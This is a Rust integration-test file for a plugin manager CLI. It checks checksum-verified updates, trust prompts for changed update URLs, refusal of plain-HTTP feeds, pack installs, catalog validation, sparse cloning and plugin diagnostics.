    let bad_digest = cli_env(&state, &["plugins", "update", "feed-bundle"], &bundle_envs);
    assert!(!bad_digest.status.success());
    assert!(
        stderr(&bad_digest).contains("checksum mismatch"),
        "{}",
        stderr(&bad_digest)
    );
    assert!(
        fs::read_to_string(bundle_target.join("plugin.yaml"))
            .unwrap()
            .contains("version: 1.0.0")
    );
    assert_eq!(
        fs::read_to_string(bundle_target.join("config.yaml")).unwrap(),
        "bundle: keep\n"
    );

    write_file(
        &bundle_feed,
        &format!(
            "version: 2.0.0\nartifacts:\n  bundle: https://archives.example/plugin.zip\n  bundle_sha256: \"{good_sha}\"\n"
        ),
    );
    let bundle_update = cli_env(&state, &["plugins", "update", "feed-bundle"], &bundle_envs);
    assert!(bundle_update.status.success(), "{}", stderr(&bundle_update));
    assert!(
        fs::read_to_string(bundle_target.join("plugin.yaml"))
            .unwrap()
            .contains("version: 2.0.0")
    );
    assert_eq!(
        fs::read_to_string(bundle_target.join("config.yaml")).unwrap(),
        "bundle: keep\n"
    );
    let bundle_check = cli_env(
        &state,
        &["plugins", "check-updates", "--json"],
        &bundle_envs,
    );
    assert!(bundle_check.status.success(), "{}", stderr(&bundle_check));
    let rows: Value = serde_json::from_str(&stdout(&bundle_check)).unwrap();
    let row = rows
        .as_array()
        .unwrap()
        .iter()
        .find(|row| row["name"] == "feed-bundle")
        .unwrap();
    assert_eq!(row["update_available"], false);

    // Trust-update-url: mismatch is needs_fixing until trusted; http is refused.
    write_plugin(
        &bundle_target,
        "feed-bundle",
        "2.0.0",
        "update_url: https://evil.example/new.yml\n",
    );
    let mismatch = cli_env(
        &state,
        &["plugins", "check-updates", "--json"],
        &bundle_envs,
    );
    let rows: Value = serde_json::from_str(&stdout(&mismatch)).unwrap();
    let row = rows
        .as_array()
        .unwrap()
        .iter()
        .find(|row| row["name"] == "feed-bundle")
        .unwrap();
    assert!(
        row["needs_fixing"]
            .as_str()
            .unwrap()
            .contains("trust-update-url"),
        "{row}"
    );
    let trust = cli(&state, &["plugins", "trust-update-url", "feed-bundle"]);
    assert!(trust.status.success(), "{}", stderr(&trust));
    assert!(stdout(&trust).contains("Trusted feed-bundle update_url"));
    let metadata: Value = serde_json::from_str(
        &fs::read_to_string(profile.join("plugins/.install-metadata.json")).unwrap(),
    )
    .unwrap();
    assert_eq!(
        metadata["feed-bundle"]["update_url"],
        "https://evil.example/new.yml"
    );
    write_plugin(
        &bundle_target,
        "feed-bundle",
        "2.0.0",
        "update_url: http://insecure.example/feed.yml\n",
    );
    let refused_trust = cli(&state, &["plugins", "trust-update-url", "feed-bundle"]);
    assert!(!refused_trust.status.success());
    assert!(
        stderr(&refused_trust).contains("Not trusted"),
        "{}",
        stderr(&refused_trust)
    );

    // Loopback feed with mutable body and the explicit insecure-HTTP test seam.
    let (base, body) = serve_mutable(String::new());
    let loop_repo = temp.path().join("loop-repo");
    init_repo(&loop_repo);
    write_plugin(
        &loop_repo,
        "loop-demo",
        "1.0.0",
        &format!("update_url: {base}/feed.yml\n"),
    );
    let _loop_sha1 = commit_all(&loop_repo, "l1");
    let loop_envs = [("HERMES_PLUGIN_ALLOW_INSECURE_HTTP", "1")];
    let loop_install = cli_env(
        &state,
        &[
            "plugins",
            "install",
            &format!("file://{}", loop_repo.display()),
            "--no-enable",
        ],
        &loop_envs,
    );
    assert!(loop_install.status.success(), "{}", stderr(&loop_install));
    let loop_manifest = fs::read_to_string(profile.join("plugins/loop-demo/plugin.yaml")).unwrap();
    assert!(loop_manifest.contains("1.0.0"));
    write_plugin(
        &loop_repo,
        "loop-demo",
        "2.0.0",
        &format!("update_url: {base}/feed.yml\n"),
    );
    let loop_sha2 = commit_all(&loop_repo, "l2");
    *body.lock().unwrap() = format!("version: 2.0.0\nartifacts:\n  git: {loop_sha2}\n");
    let loop_check = cli_env(&state, &["plugins", "check-updates", "--json"], &loop_envs);
    assert!(loop_check.status.success(), "{}", stderr(&loop_check));
    let rows: Value = serde_json::from_str(&stdout(&loop_check)).unwrap();
    let row = rows
        .as_array()
        .unwrap()
        .iter()
        .find(|row| row["name"] == "loop-demo")
        .unwrap();
    assert_eq!(row["update_available"], true);
    assert_eq!(row["current"], _loop_sha1);
    assert_eq!(row["latest"], loop_sha2);

    // Adopt: self-cloned checkout gets a provenance row; manual dir is refused.
    let self_cloned = profile.join("plugins/self-cloned");
    fs::create_dir_all(&self_cloned).unwrap();
    write_plugin(&self_cloned, "self-cloned", "1.0.0", "");
    write_file(
        &self_cloned.join(".git/config"),
        "[remote \"origin\"]\n\turl = https://github.com/example/self-cloned.git\n",
    );
    // Provide a real git repo with origin so HEAD resolution works.
    fs::remove_dir_all(&self_cloned).unwrap();
    init_repo(&self_cloned);
    write_plugin(&self_cloned, "self-cloned", "1.0.0", "");
    let adopted_sha = commit_all(&self_cloned, "adopt");
    git(
        &self_cloned,
        &[
            "remote",
            "add",
            "origin",
            "https://github.com/example/self-cloned.git",
        ],
    );
    let adopt = cli(&state, &["plugins", "adopt", "self-cloned"]);
    assert!(adopt.status.success(), "{}", stderr(&adopt));
    assert!(
        stdout(&adopt).contains("Adopted self-cloned"),
        "{}",
        stdout(&adopt)
    );
    let metadata: Value = serde_json::from_str(
        &fs::read_to_string(profile.join("plugins/.install-metadata.json")).unwrap(),
    )
    .unwrap();
    assert_eq!(metadata["self-cloned"]["revision"], adopted_sha);
    assert_eq!(
        metadata["self-cloned"]["source"],
        "https://github.com/example/self-cloned.git"
    );
    let manual = profile.join("plugins/manual-drop");
    write_plugin(&manual, "manual-drop", "1.0.0", "");
    let manual_adopt = cli(&state, &["plugins", "adopt", "manual-drop"]);
    assert!(!manual_adopt.status.success());
    assert!(
        stderr(&manual_adopt).contains("not self-cloned"),
        "{}",
        stderr(&manual_adopt)
    );
    let manual_check = cli_env(&state, &["plugins", "check-updates", "--json"], &[map_env]);
    let rows: Value = serde_json::from_str(&stdout(&manual_check)).unwrap();
    let row = rows
        .as_array()
        .unwrap()
        .iter()
        .find(|row| row["name"] == "manual-drop")
        .unwrap();
    assert_eq!(row["class"], "manual");
    assert!(
        row["reason"]
            .as_str()
            .unwrap()
            .contains("not auto-updatable")
    );
}

#[cfg(unix)]
#[test]
fn plugins_update_all_plan_pack_install_and_partial_failure() {
    let temp = TempDir::new().unwrap();
    let state = temp.path().join("home");
    let profile = seed(&state);

    // Catalog plugin updated via update-all.
    let repo = temp.path().join("update-all-repo");
    init_repo(&repo);
    write_plugin(&repo, "all-demo", "1.0.0", "");
    let sha1 = commit_all(&repo, "v1");
    write_plugin(&repo, "all-demo", "2.0.0", "");
    let sha2 = commit_all(&repo, "v2");
    let catalog = profile.join("plugin-catalog");
    let repo_url = "https://github.com/example/all-demo.git";
    write_file(
        &catalog.join("all-demo.yaml"),
        &catalog_entry("all-demo", repo_url, &sha1, ""),
    );
    let (wrapper, log) = fake_git_wrapper(temp.path());
    let real_git = String::from_utf8(Command::new("which").arg("git").output().unwrap().stdout)
        .unwrap()
        .trim()
        .to_owned();
    let repo_uri = format!("file://{}", repo.display());
    let envs = [
        ("HERMES_PLUGIN_GIT", wrapper.to_str().unwrap()),
        ("FAKE_REAL_GIT", &real_git),
        ("FAKE_GIT_LOG", log.to_str().unwrap()),
        ("FAKE_GIT_REWRITE_FROM", repo_url),
        ("FAKE_GIT_REWRITE_TO", &repo_uri),
    ];
    let install = cli_env(
        &state,
        &["plugins", "install", "all-demo", "--no-enable"],
        &envs,
    );
    assert!(install.status.success(), "{}", stderr(&install));
    let local_dir = temp.path().join("local-plug");
    write_plugin(&local_dir, "local-plug", "1.0.0", "");
    let local_install = cli(
        &state,
        &[
            "plugins",
            "install",
            local_dir.to_str().unwrap(),
            "--no-enable",
        ],
    );
    assert!(local_install.status.success(), "{}", stderr(&local_install));
    write_file(
        &catalog.join("all-demo.yaml"),
        &catalog_entry("all-demo", repo_url, &sha2, ""),
    );

    let refused = cli_env(&state, &["plugins", "update"], &envs);
    assert!(!refused.status.success());
    assert!(stderr(&refused).contains("--yes"), "{}", stderr(&refused));
    assert!(
        stderr(&refused).contains("no terminal to confirm"),
        "{}",
        stderr(&refused)
    );

    let applied = cli_env(&state, &["plugins", "update", "--yes"], &envs);
    assert!(applied.status.success(), "{}", stderr(&applied));
    let text = stdout(&applied);
    assert!(text.contains("Summary"), "{text}");
    assert!(text.contains("updated"), "{text}");
    assert!(text.contains("skipped local-plug"), "{text}");
    assert!(
        fs::read_to_string(profile.join("plugins/all-demo/plugin.yaml"))
            .unwrap()
            .contains("version: 2.0.0")
    );

    // Pack resolution/show/install with config seeding and partial failure.
    let p1 = temp.path().join("pack-p1");
    let p2 = temp.path().join("pack-p2");
    init_repo(&p1);
    write_plugin(&p1, "pack-one", "1.0.0", "");
    let p1_sha = commit_all(&p1, "p1");
    init_repo(&p2);
    write_plugin(&p2, "pack-two", "1.0.0", "");
    let p2_sha = commit_all(&p2, "p2");
    let pack = temp.path().join("hermes-pack.yaml");
    write_file(
        &pack,
        &format!(
            "name: fixture-pack\nversion: 1.0.0\nplugins:\n  - repo: file://{}\n    ref: {p1_sha}\n  - repo: file://{}\n    ref: {p2_sha}\nconfig:\n  pack-one:\n    timeout: 30\nskills:\n  - skill-one\n",
            p1.display(),
            p2.display()
        ),
    );
    let show = cli(&state, &["plugins", "pack", "show", pack.to_str().unwrap()]);
    assert!(show.status.success(), "{}", stderr(&show));
    let text = stdout(&show);
    assert!(text.contains("fixture-pack v1.0.0"), "{text}");
    assert!(text.contains("pack-one.timeout = 30"), "{text}");
    assert!(text.contains("Dry run only"), "{text}");

    // Bare pack names resolve through the curated catalog; https pack URLs use the download seam.
    write_file(
        &catalog.join("cat-pack.yaml"),
        &format!(
            "name: cat-pack\nrepo: https://github.com/example/cat-pack.git\nsha: {p1_sha}\ntier: verified\ncategory: tools\ndescription: catalog pack plugin\ncapabilities:\n  provides_tools: [pack_tool]\n"
        ),
    );
    let catalog_pack = temp.path().join("catalog-pack.yaml");
    write_file(
        &catalog_pack,
        &format!("name: catalog-ref-pack\nplugins:\n  - name: cat-pack\n    ref: {p1_sha}\n"),
    );
    let download_map = temp.path().join("pack-downloads.json");
    write_file(
        &download_map,
        &serde_json::json!({"https://packs.example/catalog-pack.yaml": catalog_pack}).to_string(),
    );
    let resolved_show = cli_env(
        &state,
        &[
            "plugins",
            "pack",
            "show",
            "https://packs.example/catalog-pack.yaml",
        ],
        &[("HERMES_PLUGIN_DOWNLOAD_MAP", download_map.to_str().unwrap())],
    );
    assert!(resolved_show.status.success(), "{}", stderr(&resolved_show));
    let text = stdout(&resolved_show);
    assert!(
        text.contains("https://github.com/example/cat-pack.git"),
        "{text}"
    );
    assert!(text.contains("pack_tool"), "{text}");

    let refused_pack = cli(
        &state,
        &["plugins", "pack", "install", pack.to_str().unwrap()],
    );
    assert!(!refused_pack.status.success());
    assert!(
        stderr(&refused_pack).contains("interactive terminal"),
        "{}",
        stderr(&refused_pack)
    );

    let pack_install = cli(
        &state,
        &[
            "plugins",
            "pack",
            "install",
            pack.to_str().unwrap(),
            "--yes",
        ],
    );
    assert!(pack_install.status.success(), "{}", stderr(&pack_install));
    let text = stdout(&pack_install);
    assert!(text.contains("2 installed, 0 failed"), "{text}");
    assert!(profile.join("plugins/pack-one/plugin.yaml").is_file());
    assert!(profile.join("plugins/pack-two/plugin.yaml").is_file());
    let config = read_config(&profile);
    assert_eq!(config["plugins"]["entries"]["pack-one"]["timeout"], 30);
    assert!(
        config["plugins"]["enabled"]
            .as_array()
            .unwrap()
            .iter()
            .any(|value| value == "pack-one")
    );

    let partial = temp.path().join("partial-pack.yaml");
    write_file(
        &partial,
        &format!(
            "name: partial-pack\nplugins:\n  - repo: file://{}\n    ref: {p1_sha}\n  - repo: file://{}\n    ref: {}\n",
            temp.path().join("missing-repo").display(),
            p2.display(),
            p2_sha
        ),
    );
    let partial_install = cli(
        &state,
        &[
            "plugins",
            "pack",
            "install",
            partial.to_str().unwrap(),
            "--yes",
            "--force",
        ],
    );
    assert!(!partial_install.status.success());
    let text = stdout(&partial_install);
    assert!(text.contains("1 installed, 1 failed"), "{text}");
}

#[test]
fn plugins_catalog_gzip_validation_fields_and_default_tier_gate() {
    let temp = TempDir::new().unwrap();
    let state = temp.path().join("home");
    let profile = seed(&state);
    let sha = "0123456789abcdef0123456789abcdef01234567";
    let live = serde_json::json!({
        "entries": [{
            "name": "gzip-one",
            "repo": "https://github.com/example/gzip-one.git",
            "sha": sha,
            "description": "Gzip catalog plugin",
            "maintainer": "Example",
            "tier": "official",
            "category": "tools",
            "version": "1.2.3",
            "title": "Gzip One",
            "image": "https://raw.githubusercontent.com/example/gzip-one/main/icon.png",
            "screenshots": ["https://raw.githubusercontent.com/example/gzip-one/main/shot.png", "https://evil.example/x.png"],
            "readme": false,
            "onboarding": true,
            "default": true,
            "known_issues": ["requires local daemon"],
            "capabilities": {"provides_tools": ["gzip_tool"]}
        }],
        "removed": []
    })
    .to_string();
    let mut encoder = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
    std::io::Write::write_all(&mut encoder, live.as_bytes()).unwrap();
    let compressed = encoder.finish().unwrap();
    let base = serve_gzip(compressed);
    let catalog_url = format!("{base}/catalog.json");
    let search = cli_env(
        &state,
        &["plugins", "search", "--json"],
        &[("HERMES_PLUGIN_CATALOG_URL", &catalog_url)],
    );
    assert!(search.status.success(), "{}", stderr(&search));
    let parsed: Value = serde_json::from_str(&stdout(&search)).unwrap();
    let row = &parsed["results"][0];
    assert_eq!(row["name"], "gzip-one");
    assert_eq!(
        row["image"],
        "https://raw.githubusercontent.com/example/gzip-one/main/icon.png"
    );
    assert_eq!(row["screenshots"].as_array().unwrap().len(), 1);
    assert_eq!(row["readme"], false);
    assert_eq!(row["onboarding"], true);
    assert_eq!(row["default"], true);
    assert_eq!(row["known_issues"][0], "requires local daemon");

    // Local catalog validation drops non-GitHub images/screenshots and community defaults.
    write_file(
        &profile.join("plugin-catalog/community-one.yaml"),
        &format!(
            "name: community-one\nrepo: https://github.com/example/community-one.git\nsha: {sha}\ntier: community\ncategory: tools\nversion: \"1.0.0\"\nimage: http://evil.example/icon.png\nscreenshots:\n  - https://raw.githubusercontent.com/example/community-one/main/a.png\n  - https://evil.example/b.png\ndefault: true\n"
        ),
    );
    let local = cli(&state, &["plugins", "search", "community-one", "--json"]);
    assert!(local.status.success(), "{}", stderr(&local));
    let parsed: Value = serde_json::from_str(&stdout(&local)).unwrap();
    let row = &parsed["results"][0];
    assert_eq!(row["image"], "");
    assert_eq!(row["screenshots"].as_array().unwrap().len(), 1);
    assert_eq!(row["default"], false);
}

#[cfg(unix)]
#[test]
fn plugins_install_shallow_sparse_clone_and_clone_timeout_config_warning() {
    let temp = TempDir::new().unwrap();
    let state = temp.path().join("home");
    let profile = seed(&state);
    write_file(
        &profile.join("config.yaml"),
        "plugins:\n  clone_timeout_seconds: 0\n",
    );
    let repo = temp.path().join("sparse-repo");
    init_repo(&repo);
    write_plugin(&repo.join("plugins/sub"), "sparse-demo", "1.0.0", "");
    let _sha = commit_all(&repo, "v1");
    let (wrapper, log) = fake_git_wrapper(temp.path());
    let real_git = String::from_utf8(Command::new("which").arg("git").output().unwrap().stdout)
        .unwrap()
        .trim()
        .to_owned();
    let repo_url = "https://github.com/example/sparse-demo.git";
    let repo_uri = format!("file://{}", repo.display());
    let install = cli_env(
        &state,
        &[
            "plugins",
            "install",
            "https://github.com/example/sparse-demo.git/plugins/sub",
            "--no-enable",
        ],
        &[
            ("HERMES_PLUGIN_GIT", wrapper.to_str().unwrap()),
            ("FAKE_REAL_GIT", &real_git),
            ("FAKE_GIT_LOG", log.to_str().unwrap()),
            ("FAKE_GIT_REWRITE_FROM", repo_url),
            ("FAKE_GIT_REWRITE_TO", &repo_uri),
        ],
    );
    assert!(install.status.success(), "{}", stderr(&install));
    assert!(
        stderr(&install).contains("plugins.clone_timeout_seconds must be a positive integer"),
        "{}",
        stderr(&install)
    );
    assert!(
        fs::read_to_string(profile.join("plugins/sparse-demo/plugin.yaml"))
            .unwrap()
            .contains("name: sparse-demo")
    );
    let log_text = fs::read_to_string(&log).unwrap();
    assert!(log_text.contains("--depth 1"), "{log_text}");
    assert!(log_text.contains("--filter=blob:none"), "{log_text}");
    assert!(log_text.contains("--no-checkout"), "{log_text}");
    assert!(
        log_text.contains("config core.sparseCheckout true"),
        "{log_text}"
    );
    assert!(log_text.contains("checkout --quiet HEAD"), "{log_text}");
    // The installed tree is the subdirectory, not the full repo.
    assert!(!profile.join("plugins/sparse-demo/plugins").exists());
}

#[cfg(unix)]
#[test]
fn plugins_doctor_python_requirements_probe_and_manifest_v2_diagnostics() {
    use std::os::unix::fs::PermissionsExt;
    let temp = TempDir::new().unwrap();
    let state = temp.path().join("home");
    let profile = seed(&state);
    let _ = profile;
    let plugin = temp.path().join("dep-doctor");
    write_plugin(
        &plugin,
        "dep-doctor",
        "1.0.0",
        "python_dependencies:\n  - \"demo-missing>=1,<2\"\nrequires_plugins:\n  - id: other-plugin\n    version_range: \">=1\"\n  - version_range: \">=1\"\nconfig_schema:\n  weird:\n    type: bogus\n",
    );
    let script = temp.path().join("doctor-python.sh");
    write_file(
        &script,
        r#"#!/bin/sh
case "$4" in
  HERMES_VALIDATE_JSON:) printf '%s\n' 'HERMES_VALIDATE_JSON:{"tools":[],"hooks":[]}' ;;
  *) printf '%s\n' 'HERMES_PLUGIN_DEPS_JSON:{"missing":["demo-missing>=1,<2"]}' ;;
esac
"#,
    );
    let mut permissions = fs::metadata(&script).unwrap().permissions();
    permissions.set_mode(0o755);
    fs::set_permissions(&script, permissions).unwrap();
    let missing = cli_env(
        &state,
        &["plugins", "doctor", plugin.to_str().unwrap(), "--ci"],
        &[("HERMES_PLUGIN_PYTHON", script.to_str().unwrap())],
    );
    assert!(!missing.status.success());
    let text = stdout(&missing);
    assert!(
        text.contains("Unsatisfied Python requirements in this runtime: demo-missing>=1,<2"),
        "{text}"
    );
    assert!(text.contains("requires_plugins entry"), "{text}");
    assert!(text.contains("version ranges are advisory"), "{text}");
    assert!(text.contains("declares unknown type \"bogus\""), "{text}");

    let satisfied_script = temp.path().join("doctor-python-ok.sh");
    write_file(
        &satisfied_script,
        r#"#!/bin/sh
case "$4" in
  HERMES_VALIDATE_JSON:) printf '%s\n' 'HERMES_VALIDATE_JSON:{"tools":[],"hooks":[]}' ;;
  *) printf '%s\n' 'HERMES_PLUGIN_DEPS_JSON:{"missing":[]}' ;;
esac
"#,
    );
    let mut permissions = fs::metadata(&satisfied_script).unwrap().permissions();
    permissions.set_mode(0o755);
    fs::set_permissions(&satisfied_script, permissions).unwrap();
    let satisfied = cli_env(
        &state,
        &["plugins", "doctor", plugin.to_str().unwrap(), "--ci"],
        &[("HERMES_PLUGIN_PYTHON", satisfied_script.to_str().unwrap())],
    );
    assert!(
        !satisfied.status.success(),
        "unknown config schema type still fails"
    );
    assert!(
        !stdout(&satisfied).contains("Unsatisfied Python requirements"),
        "{}",
        stdout(&satisfied)
    );

    // pyproject.toml [project].dependencies is the effective declaration when present.
    let pyproject_plugin = temp.path().join("pyproject-doctor");
    write_plugin(&pyproject_plugin, "pyproject-doctor", "1.0.0", "");
    write_file(
        &pyproject_plugin.join("pyproject.toml"),
        "[project]\nname = \"pyproject-doctor\"\nversion = \"1.0.0\"\ndependencies = [\"demo-missing>=1,<2\"]\n",
    );
    let pyproject_check = cli_env(
        &state,
        &[
            "plugins",
            "doctor",
            pyproject_plugin.to_str().unwrap(),
            "--ci",
        ],
        &[("HERMES_PLUGIN_PYTHON", script.to_str().unwrap())],
    );
    assert!(!pyproject_check.status.success());
    assert!(
        stdout(&pyproject_check)
            .contains("Unsatisfied Python requirements in this runtime: demo-missing>=1,<2"),
        "{}",
        stdout(&pyproject_check)
    );
    write_file(
        &pyproject_plugin.join("pyproject.toml"),
        "[project\nname = \"broken\"\n",
    );
    let broken_pyproject = cli(
        &state,
        &[
            "plugins",
            "doctor",
            pyproject_plugin.to_str().unwrap(),
            "--ci",
        ],
    );
    assert!(!broken_pyproject.status.success());
    assert!(
        stdout(&broken_pyproject).contains("Invalid pyproject.toml"),
        "{}",
        stdout(&broken_pyproject)
    );
}
